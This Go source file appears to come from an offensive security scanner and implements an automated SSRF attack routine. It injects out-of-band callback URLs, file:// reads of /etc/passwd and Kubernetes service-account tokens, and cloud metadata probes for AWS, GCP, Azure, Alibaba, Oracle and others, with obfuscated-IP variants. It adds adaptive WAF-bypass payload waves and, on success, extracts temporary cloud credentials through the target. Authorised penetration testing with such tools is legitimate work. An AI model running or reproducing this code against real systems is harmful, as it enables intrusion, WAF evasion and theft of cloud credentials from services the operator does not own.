package validators

import (
	"context"
	"fmt"
	"net/http"
	"net/url"
	"os"
	"regexp"
	"strings"
	"time"

	"github.com/Autumn-27/artex/config"
	"github.com/Autumn-27/artex/payload"
)

var (
	reK8sJWT = regexp.MustCompile(`eyJ[A-Za-z0-9_-]{6,}\.eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{16,}={0,2}`)
	reAWSAMI = regexp.MustCompile(`\bami-[0-9a-f]{8,17}\b`)
)

func ssrfAllowInternalTargets() bool {
	return config.AllowInternalTargets() ||
		strings.TrimSpace(os.Getenv("ARTEX_ALLOW_INTERNAL_TARGETS")) == "1" ||
		strings.TrimSpace(os.Getenv("ARTEX_ALLOW_PRIVATE_LAB")) == "1"
}

func looksLikeHTMLResponse(body string) bool {
	low := strings.ToLower(body)
	if len(low) > 4096 {
		low = low[:4096]
	}
	return strings.Contains(low, "<!doctype html") || strings.Contains(low, "<html") || strings.Contains(low, "<body")
}

// SSRFOOB 是外带回连的接入面：工具层用 listener.Manager 实现它（起临时监听、
// 按超时查会话 Preview 是否含 token），validators 包保持纯函数。
type SSRFOOB struct {
	// Base 是回连 URL 前缀（不含 token），形如 http://<LHOST>:<LPORT>。
	// 空 = 无法外带（未配置出口解析/监听不可用），OOB 探针跳过。
	Base string
	// AltBases 补充多协议 OAST 回调地址（DNS/LDAP/RMI），供 JNDI/SSRF 并发探测。
	AltBases []string
	// Note 是外带通道不可用时的说明（透传进结果 Note）。
	Note string
	// Wait 是 OOB 等待时长（<=0 用默认 8s）。
	Wait time.Duration
	// WaitOOB 阻塞等待回连命中：返回 true 表示有连接携带 token。工具层查
	// listener 会话 Preview 实现。
	WaitOOB func(token string, timeout time.Duration) bool
	Spec    *TargetSpec
}

// RunSSRF 验证 SSRF 类，三组探针：
//  1. OOB 型——参数注入回连 URL（http://cb/<token>），目标侧发起请求即命中；
//  2. 文件读取响应型——file:///etc/passwd 等探针；
//  3. 云元数据型——AWS/GCP/Azure/Alibaba/ECS 及 IP 混淆变体，并通过注入点直接深取临时凭据。
func RunSSRF(ctx context.Context, client *http.Client, targetURL, param, token string, oob SSRFOOB) *Result {
	var spec TargetSpec
	if oob.Spec != nil {
		spec = *oob.Spec
	}
	var probes []ProbeResult
	wafBlocked := false
	rateLimited := false
	var retryAfterMs int64
	_ = ssrfAllowInternalTargets()

	// 1) OOB 回连（最优先，含 URL 解析差异与白名单绕过形态；命中即结束）
	if oob.Base != "" && oob.WaitOOB != nil {
		oobURL := oob.Base + "/" + token
		st0, _, hdr0, _, _ := doSpecProbe(ctx, client, targetURL, param, oobURL, spec)
		trackProbeTelemetry(st0, hdr0, &wafBlocked, &rateLimited, &retryAfterMs)
		uTarget, _ := url.Parse(targetURL)
		trustedHost := ""
		if uTarget != nil {
			trustedHost = uTarget.Hostname()
		}
		for _, cand := range payload.SynthesizeAdaptivePayloads(payload.AdaptiveSpec{
			VulnClass:   "ssrf",
			WAFVendor:   wafVendorOrGeneric(spec.WAFVendor),
			Nonce:       token,
			TargetHost:  trustedHost,
			CallbackURL: oob.Base,
		}) {
			if strings.Contains(cand.Payload, token) {
				stC, _, hdrC, _, _ := doSpecProbe(ctx, client, targetURL, param, cand.Payload, spec)
				trackProbeTelemetry(stC, hdrC, &wafBlocked, &rateLimited, &retryAfterMs)
			}
		}
		for _, alt := range oob.AltBases {
			alt = strings.TrimSpace(alt)
			if alt == "" {
				continue
			}
			altPayload := alt
			if (strings.HasPrefix(alt, "http://") || strings.HasPrefix(alt, "https://")) && !strings.Contains(alt, token) {
				altPayload = strings.TrimRight(alt, "/") + "/" + token
			}
			stA, _, hdrA, _, _ := doSpecProbe(ctx, client, targetURL, param, altPayload, spec)
			trackProbeTelemetry(stA, hdrA, &wafBlocked, &rateLimited, &retryAfterMs)
		}
		for _, cp := range spec.CustomPayloads {
			if cp != "" {
				stCP, _, hdrCP, _, _ := doSpecProbe(ctx, client, targetURL, param, strings.ReplaceAll(cp, "__OAST_URL__", oobURL), spec)
				trackProbeTelemetry(stCP, hdrCP, &wafBlocked, &rateLimited, &retryAfterMs)
			}
		}
		for _, hp := range spec.HintPayloads {
			if hp != "" {
				stHP, _, hdrHP, _, _ := doSpecProbe(ctx, client, targetURL, param, strings.ReplaceAll(hp, "__OAST_URL__", oobURL), spec)
				trackProbeTelemetry(stHP, hdrHP, &wafBlocked, &rateLimited, &retryAfterMs)
			}
		}
		wait := oob.Wait
		if wait <= 0 {
			wait = 8 * time.Second
		}
		hit := oob.WaitOOB(token, wait)
		probes = append(probes, ProbeResult{
			Name: "oob_callback", Injected: oobURL, Hit: hit,
			Detail: verdictText(hit,
				"目标侧发起了对回连地址的请求（OOB 会话捕获到探针 token）——SSRF 执行级证据",
				fmt.Sprintf("等待 %s 内未见回连", wait.Truncate(time.Millisecond)),
			),
		})
		if hit {
			return finalizeResultTelemetry(joinProbes("ssrf", token, probes, "OOB 命中：带外执行级证据。"), spec, wafBlocked, rateLimited, retryAfterMs)
		}
		if wafBlocked && len(spec.CustomPayloads) == 0 {
			oobSpec := spec
			if trustedHost != "" && headerCI(oobSpec.Headers, "Host") == "" {
				oobSpec = withBypassHeaders(oobSpec, map[string]string{"Host": trustedHost})
			}
			budget := resolveWaveBudget(spec, spec.AdaptiveWAFWaves, spec.UnlimitedWAFWaves)
			seenOOB := map[string]bool{oobURL: true}
			stagnant := 0
			sentAny := false
			for wave := 0; budget.canContinue(ctx, wave, stagnant); wave++ {
				batch := adaptiveWAFPayloadsWave("ssrf", oobSpec, token, oob.Base, wave, seenOOB)
				if len(batch) == 0 {
					stagnant++
					continue
				}
				stagnant = 0
				for _, av := range batch {
					if ctx != nil && ctx.Err() != nil {
						break
					}
					if !strings.Contains(av, token) {
						continue
					}
					stW, _, hdrW, _, _ := doSpecProbe(ctx, client, targetURL, param, av, spec)
					trackProbeTelemetry(stW, hdrW, &wafBlocked, &rateLimited, &retryAfterMs)
					sentAny = true
				}
			}
			if sentAny {
				retryWait := wait
				if retryWait > 4*time.Second {
					retryWait = 4 * time.Second
				}
				hitW := oob.WaitOOB(token, retryWait)
				probes = append(probes, ProbeResult{
					Name: "oob_callback_waf_bypass", Injected: oobURL, Hit: hitW,
					Detail: verdictText(hitW, "WAF 绕过 OOB 变体触发带外回连命中", fmt.Sprintf("WAF 绕过 OOB 复测等待 %s 未见回连", retryWait.Truncate(time.Millisecond))),
				})
				if hitW {
					return finalizeResultTelemetry(joinProbes("ssrf", token, probes, "WAF bypass OOB SSRF confirmed"), spec, wafBlocked, rateLimited, retryAfterMs)
				}
			}
		}
	}

	// 2) 文件读取响应型（SSRF-with-response 最常见形态）
	_, baseBody, _, _, _ := baselineForSpec(ctx, client, targetURL, spec)
	type respProbe struct {
		name    string
		value   string
		signals []string
	}
	fileProbes := []respProbe{
		{"file_passwd", "file:///etc/passwd", []string{"root:x:0:0", "root:x:0"}},
		{"file_win", "file:///c:/windows/win.ini", []string{"[fonts]", "[extensions]"}},
	}
	for _, fp := range fileProbes {
		if ctx != nil && ctx.Err() != nil {
			break
		}
		st, body, hdr, _, err := doSpecProbe(ctx, client, targetURL, param, fp.value, spec)
		trackProbeTelemetry(st, hdr, &wafBlocked, &rateLimited, &retryAfterMs)
		sigHit := firstDifferentialHit(baseBody, body, fp.value, fp.signals)
		hit := err == nil && sigHit != ""
		probes = append(probes, ProbeResult{
			Name: fp.name, Injected: fp.value, Hit: hit,
			Detail: verdictText(hit,
				"响应含读取内容强特征（"+sigHit+"）——SSRF 读文件确认",
				"响应无文件内容特征",
			),
		})
		if hit {
			return finalizeResultTelemetry(joinProbes("ssrf", token, probes, "响应回读型命中：目标把内网/本地资源内容带回了响应。"), spec, wafBlocked, rateLimited, retryAfterMs)
		}
	}

	// 3) 云元数据与 IP 编码绕过矩阵
	metaProbes := []respProbe{
		{"meta_aws", "http://169.254.169.254/latest/meta-data/", []string{"instance-id", "iam/security-credentials"}},
		{"meta_aws_hex", "http://0xa9fea9fe/latest/meta-data/", []string{"instance-id", "iam/security-credentials"}},
		{"meta_aws_octal", "http://0251.0376.0251.0376/latest/meta-data/", []string{"instance-id", "iam/security-credentials"}},
		{"meta_aws_dword", "http://2852039166/latest/meta-data/", []string{"instance-id", "iam/security-credentials"}},
		{"meta_aws_ipv6", "http://[::ffff:169.254.169.254]/latest/meta-data/", []string{"instance-id", "iam/security-credentials"}},
		{"meta_ecs", "http://169.254.170.2/v2/credentials/", []string{"AccessKeyId", "SecretAccessKey", "RoleArn"}},
		{"meta_gcp", "http://metadata.google.internal/computeMetadata/v1/", []string{`"projectId"`, `"numericProjectId"`, "service-accounts/"}},
		{"meta_azure", "http://169.254.169.254/metadata/instance?api-version=2021-02-01", []string{`"subscriptionId"`, `"vmId"`, `"azEnvironment"`}},
		{"meta_azure_token", "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/", []string{`"access_token"`}},
		{"meta_alibaba", "http://100.100.100.200/latest/meta-data/", []string{"instance-id", "ram/security-credentials", "owner-account-id"}},
		{"meta_tencent", "http://metadata.tencentyun.com/latest/meta-data/", []string{"instance-id", "cam/security-credentials"}},
		{"meta_huawei", "http://169.254.169.254/openstack/latest/meta_data.json", []string{`"availability_zone"`, `"project_id"`}},
		{"meta_oracle", "http://169.254.169.254/opc/v2/instance/", []string{`"compartmentId"`, `"canonicalRegionName"`}},
		{"meta_digitalocean", "http://169.254.169.254/metadata/v1.json", []string{`"droplet_id"`, `"floating_ip"`}},
		{"meta_k8s", "file:///var/run/secrets/kubernetes.io/serviceaccount/token", nil},
	}
	var creds []CloudCredentials
	for _, mp := range metaProbes {
		if ctx != nil && ctx.Err() != nil {
			break
		}
		probeSpec := spec
		if mp.name == "meta_gcp" {
			probeSpec = withBypassHeaders(spec, map[string]string{"Metadata-Flavor": "Google"})
		} else if mp.name == "meta_azure" || mp.name == "meta_azure_token" {
			probeSpec = withBypassHeaders(spec, map[string]string{"Metadata": "true"})
		} else if mp.name == "meta_oracle" && headerCI(spec.Headers, "Authorization") == "" {
			probeSpec = withBypassHeaders(spec, map[string]string{"Authorization": "Bearer Oracle"})
		}
		st, body, hdr, _, err := doSpecProbe(ctx, client, targetURL, param, mp.value, probeSpec)
		trackProbeTelemetry(st, hdr, &wafBlocked, &rateLimited, &retryAfterMs)
		hit := false
		if err == nil && !strings.Contains(body, mp.value) {
			if mp.name == "meta_k8s" {
				jwtMatch := reK8sJWT.FindString(body)
				hit = jwtMatch != "" && !strings.Contains(baseBody, jwtMatch)
			} else if mp.name == "meta_azure_token" {
				hit = firstDifferentialHit(baseBody, body, mp.value, mp.signals) != "" &&
					(strings.Contains(body, `"token_type"`) || strings.Contains(body, `"expires_in"`) || strings.Contains(body, `"resource"`))
			} else {
				hit = firstDifferentialHit(baseBody, body, mp.value, mp.signals) != "" ||
					(strings.HasPrefix(mp.name, "meta_aws") && isAWSMetaBodyHit(baseBody, body))
			}
		}
		probes = append(probes, ProbeResult{
			Name: mp.name, Injected: mp.value, Hit: hit,
			Detail: verdictText(hit,
				"响应含云元数据特征——SSRF 打到云元数据服务",
				"响应无元数据特征",
			),
		})
		if hit {
			creds = ProbeCloudMetaViaTarget(ctx, client, targetURL, param, mp.value, mapName(mp.name), probeSpec)
			if len(creds) > 0 {
				r := joinProbes("ssrf", token, probes, "云元数据命中且经目标注入点提取到凭据（见 credentials 字段）。")
				r.Credentials = creds
				return finalizeResultTelemetry(r, spec, wafBlocked, rateLimited, retryAfterMs)
			}
			return finalizeResultTelemetry(joinProbes("ssrf", token, probes, "云元数据命中：按云凭据泄露路径评估影响（凭据深取未成功，可手动跑完整载荷）。"), spec, wafBlocked, rateLimited, retryAfterMs)
		}
	}
	if wafBlocked && len(spec.CustomPayloads) == 0 {
		budget := resolveWaveBudget(spec, spec.AdaptiveWAFWaves, spec.UnlimitedWAFWaves)
		seenSSRF := map[string]bool{}
		wafMetaTargets := []struct {
			base    string
			hdrs    map[string]string
			signals []string
			vendor  string
		}{
			{"http://169.254.169.254/latest/meta-data/", nil, []string{"instance-id", "iam/security-credentials", "root:x:0:0"}, "aws"},
			{"http://169.254.169.254/metadata/instance?api-version=2021-02-01", map[string]string{"Metadata": "true"}, []string{`"subscriptionId"`, `"vmId"`, `"azEnvironment"`}, "azure"},
			{"http://metadata.google.internal/computeMetadata/v1/", map[string]string{"Metadata-Flavor": "Google"}, []string{`"projectId"`, `"numericProjectId"`, "service-accounts/"}, "gcp"},
			{"http://100.100.100.200/latest/meta-data/", nil, []string{"instance-id", "ram/security-credentials", "owner-account-id"}, "alibaba"},
			{"http://169.254.169.254/opc/v2/instance/", map[string]string{"Authorization": "Bearer Oracle"}, []string{`"compartmentId"`, `"canonicalRegionName"`}, "oracle"},
		}
		stagnant := 0
		for wave := 0; budget.canContinue(ctx, wave, stagnant); wave++ {
			waveAdded := 0
			for _, mt := range wafMetaTargets {
				if ctx != nil && ctx.Err() != nil {
					break
				}
				pSpec := spec
				if len(mt.hdrs) > 0 {
					if mt.vendor == "oracle" && headerCI(spec.Headers, "Authorization") != "" {
						pSpec = spec
					} else {
						pSpec = withBypassHeaders(spec, mt.hdrs)
					}
				}
				batch := adaptiveWAFPayloadsWave("ssrf", pSpec, token, mt.base, wave, seenSSRF)
				waveAdded += len(batch)
				for _, av := range batch {
					if ctx != nil && ctx.Err() != nil {
						break
					}
					st, body, hdr, _, err := doSpecProbe(ctx, client, targetURL, param, av, pSpec)
					trackProbeTelemetry(st, hdr, nil, &rateLimited, &retryAfterMs)
					hit := err == nil && !strings.Contains(body, av) &&
						(firstDifferentialHit(baseBody, body, av, mt.signals) != "" ||
							(mt.vendor == "aws" && isAWSMetaBodyHit(baseBody, body)))
					probes = append(probes, ProbeResult{
						Name: "ssrf_waf_bypass", Injected: av, Hit: hit,
						Detail: verdictText(hit, "WAF 自适应 SSRF 变体命中内网/云元数据", "WAF SSRF 变体未命中"),
					})
					if hit {
						r := joinProbes("ssrf", token, probes, "WAF bypass SSRF confirmed")
						if creds := ProbeCloudMetaViaTarget(ctx, client, targetURL, param, av, mt.vendor, pSpec); len(creds) > 0 {
							r.Credentials = creds
						}
						return finalizeResultTelemetry(r, spec, wafBlocked, rateLimited, retryAfterMs)
					}
				}
			}
			if waveAdded == 0 {
				stagnant++
			} else {
				stagnant = 0
			}
		}
	}
	note := ""
	if oob.Note != "" {
		note = oob.Note
	}
	return finalizeResultTelemetry(joinProbes("ssrf", token, probes, note), spec, wafBlocked, rateLimited, retryAfterMs)
}

// mapName 把探针名映射到云厂商（凭据深取入口用）。
func mapName(probeName string) string {
	switch {
	case strings.HasPrefix(probeName, "meta_gcp"):
		return "gcp"
	case strings.HasPrefix(probeName, "meta_azure"):
		return "azure"
	case strings.HasPrefix(probeName, "meta_alibaba"):
		return "alibaba"
	case strings.HasPrefix(probeName, "meta_tencent"):
		return "tencent"
	case strings.HasPrefix(probeName, "meta_huawei"):
		return "huawei"
	case strings.HasPrefix(probeName, "meta_oracle"):
		return "oracle"
	case strings.HasPrefix(probeName, "meta_digitalocean"):
		return "digitalocean"
	case strings.HasPrefix(probeName, "meta_k8s"):
		return "k8s"
	default:
		return "aws"
	}
}

// containsAny 判断响应是否含任一强特征。
func containsAny(body string, signals []string) bool {
	for _, s := range signals {
		if s != "" && stringsContains(body, s) {
			return true
		}
	}
	return false
}

// firstHit 返回首个命中的特征串（给结论文案用）。
func firstHit(body string, signals []string) string {
	for _, s := range signals {
		if s != "" && stringsContains(body, s) {
			return s
		}
	}
	return ""
}

func isAWSMetaBodyHit(baseBody, body string) bool {
	if looksLikeHTMLResponse(body) {
		return false
	}
	if reAWSAMI.MatchString(body) && !reAWSAMI.MatchString(baseBody) {
		return true
	}
	if strings.Contains(body, "ami-launch-index") && strings.Contains(body, "ami-manifest-path") &&
		(!strings.Contains(baseBody, "ami-launch-index") || !strings.Contains(baseBody, "ami-manifest-path")) {
		return true
	}
	return false
}

func firstDifferentialHit(baseBody, body, injectedURL string, signals []string) string {
	if injectedURL != "" && strings.Contains(body, injectedURL) {
		return ""
	}
	for _, s := range signals {
		if s != "" && stringsContains(body, s) && !stringsContains(baseBody, s) {
			return s
		}
	}
	return ""
}
